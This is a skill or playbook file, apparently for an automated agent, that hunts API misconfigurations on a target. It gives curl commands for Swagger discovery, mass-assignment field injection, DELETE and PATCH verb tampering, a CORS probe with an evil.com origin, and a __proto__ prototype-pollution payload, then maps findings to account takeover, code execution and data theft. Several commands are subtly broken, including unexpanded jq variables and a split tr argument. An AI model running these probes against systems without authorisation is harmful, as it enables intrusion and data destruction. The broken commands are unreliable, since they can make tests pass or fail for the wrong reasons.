---
name: hunt-api-misconfig
description: "Hunt API security misconfiguration — mass assignment, prototype pollution, HTTP verb tampering, CORS bypass, OData/WAF bypass, Swagger exposure. Detect via anomalous responses, header analysis, payload testing, and spec discovery. Chain to ATO, RCE, auth bypass, subdomain takeover, and data exfiltration."
sources: public_research, cisa-kev, swagger-analysis
report_count: 1
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "REST/GraphQL endpoints responding with unusual data types or arrays"
  - "PUT/PATCH requests allowing unauthorized field modification"
  - "Swagger/OpenAPI docs exposing internal endpoints"
  - "CORS misconfiguration allowing cross-origin requests"
  - "OData/WAF bypass indicators in request/response patterns"
requires:
  - "Target exposes API documentation (Swagger/OpenAPI) or endpoints"
  - "Ability to send varied HTTP methods and payloads"
  - "Access to API response samples for baseline comparison"
  - "Authorization tokens or session cookies for testing"
  - "Network connectivity to API endpoints"
skip_if:
  - "Target is purely HTML web application without API endpoints"
  - "API requires authenticated access and no public documentation"
  - "All endpoints return strict 401/403 on unauthorized methods"
related_skills:
  hunt-auth-bypass: "API misconfig often enables auth bypass (token exposure, privilege escalation)"
  hunt-ato: "Mass assignment leads directly to account takeover"
  hunt-subdomain: "Swagger exposure reveals internal subdomains for takeover"
  hunt-rce: "Prototype pollution can lead to remote code execution"

## GRAPH

### 1. DISCOVER_SPEC
type: probe
action: "Locate API specification via common paths"
run: |
  curl -sk "https://$TARGET/swagger.json" -o /dev/null -w "%{http_code}"
  curl -sk "https://$TARGET/api-docs" -o /dev/null -w "%{http_code}"
  curl -sk "https://$TARGET/.openapi.json" -o /dev/null -w "%{http_code}"
  curl -sk "https://$TARGET/$ENDPOINT/docs" -o /dev/null -w "%{http_code}"
pass: "Swagger/OpenAPI spec found (200/301/302)"
  → 2. ANALYZE_SCHEMA
fail: "No spec discovered" → 4. TEST_METHODS
note: "Default paths: /swagger.json, /api-docs, /openapi.json"

### 2. ANALYZE_SCHEMA
type: detect
action: "Parse discovered spec for endpoints, parameters, and data types"
run: |
  curl -sk "https://$TARGET/swagger.json" | jq -r '.paths | keys[]' | sort -u > /tmp/api_endpoints.txt
  curl -sk "https://$TARGET/swagger.json" | jq -r '.components.schemas | keys[]' | sort -u > /tmp/object_types.txt
  curl -sk "https://$TARGET/swagger.json" | jq -r '.components.parameters | keys[]' | sort -u > /tmp/parameters.txt
pass: "Endpoints, schemas, and parameters extracted"
  → 3. TEST_MASS_ASSIGN
fail: "Spec parse failed" → 4. TEST_METHODS
note: "Focus on user-controllable properties and nested objects"

### 3. TEST_MASS_ASSIGN
type: exploit
action: "Test mass assignment by adding unexpected fields to POST/PUT requests"
run: |
  # Extract target schema
  curl -sk "https://$TARGET/swagger.json" | jq -r '.components.schemas["$OBJECT"] | .properties | keys[]' | tr '
' ',' > /tmp/properties.txt
  # Add malicious field
  MALFIELD=$(head -c 8 /dev/urandom | od -An -t x | tr -d ' '
)
  curl -sk -X POST "https://$TARGET/api/users" \
    -H "Content-Type: application/json" \
    -d "$(curl -sk "https://$TARGET/api/users" | jq -c '. | {"$MALFIELD": "test"}')"
  # Check if field persisted
  curl -sk "https://$TARGET/api/users/1" | jq -r 'has("$MALFIELD")'
pass: "Unexpected field appears in response or database" → 5. WRITE_FINDING
fail: "Field ignored or request fails" → 6. TEST_PROTOTYPE
note: "Try nested objects for deeper exploitation"

### 4. TEST_METHODS
type: probe
action: "Test HTTP verb tampering and unauthorized access"
run: |
  # Verb tampering
  curl -sk -X DELETE "https://$TARGET/api/resource/1" -o /dev/null -w "%{http_code}"
  curl -sk -X PATCH "https://$TARGET/api/resource/1" -o /dev/null -w "%{http_code}"
  # CORS bypass attempt
  curl -sk -H "Origin: https://evil.com" -H "Access-Control-Request-Method: GET" \
    -H "Access-Control-Request-Headers: X-Requested-With" \
    "https://$TARGET/api/data" -o /dev/null -w "%{http_code}"
pass: "Unauthorized method succeeds (200/201/202) or CORS allows cross-origin"
  → 5. WRITE_FINDING
fail: "All unauthorized methods blocked" → 6. TEST_PROTOTYPE
note: "Document which verbs bypass auth"

### 5. WRITE_FINDING
type: report
severity: Medium
  title: "API Misconfiguration — $VULN_TYPE on $ENDPOINT"
  evidence:
    - "Swagger spec location and endpoint screenshots"
    - "Request/response showing unauthorized field modification"
  note: "Severity: High if leads to ATO or RCE. Medium for auth bypass/CORS. Low for data exposure."

### 6. TEST_PROTOTYPE
type: exploit
action: "Test prototype pollution via JSON object prototype modification"
run: |
  MALFIELD="__proto__"
  curl -sk -X POST "https://$TARGET/api/objects" \
    -H "Content-Type: application/json" \
    -d "{\"test\": {\"$MALFIELD\": {\"polluted\": true}}}"
  # Check for prototype pollution
  curl -sk "https://$TARGET/api/objects/1" | grep -q "polluted" && echo "PROTOTYPE_POLLUTION_SUCCESS"
pass: "Prototype property accessible across objects" → 5. WRITE_FINDING
fail: "No pollution detected" → 7. NOT_VULNERABLE
note: "Common in Node.js/Express applications"

### 7. NOT_VULNERABLE
type: report
severity: none
action: "API appears properly configured. Record and move on."

## VALIDATION

Before reporting, confirm ALL three:
1. The misconfiguration is reproducible across multiple requests (not one-off success)
2. Impact can be demonstrated (data modification, unauthorized access, or escalation)
3. Evidence shows the vulnerability exists in the API specification or allows access to additional resources

False positives:
- Legitimate API features (not misconfigurations) — verify against spec
- Authentication required but testing shows proper enforcement
- CORS configured correctly but allowing same-origin requests only

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Mass assignment on user endpoint | hunt-ato | Account takeover via privilege escalation or email change |
| Prototype pollution in Node.js API | hunt-rce | Remote code execution via polluted __proto__ functions |
| CORS bypass + auth token exposure | hunt-auth-bypass | Cross-origin credential theft and session hijacking |
| Swagger reveals internal endpoints | hunt-subdomain | Subdomain takeover via discovered internal services |
| API exposes PII endpoints | data-exfiltration | Direct data theft via misconfigured read endpoints |

## REFERENCES

- OWASP API Security Top 10: A1: Broken Object Level Authorization, A2: Broken Authentication, A3: Sensitive Data Exposure
- Swagger security best practices documentation
- CISA KEV catalog for API-related CVEs
- Nuclei templates: api-security, swagger-exposure, cors-misconfiguration
- Related skills: hunt-ato, hunt-auth-bosp, hunt-subdomain, hunt-rce, data-exfiltration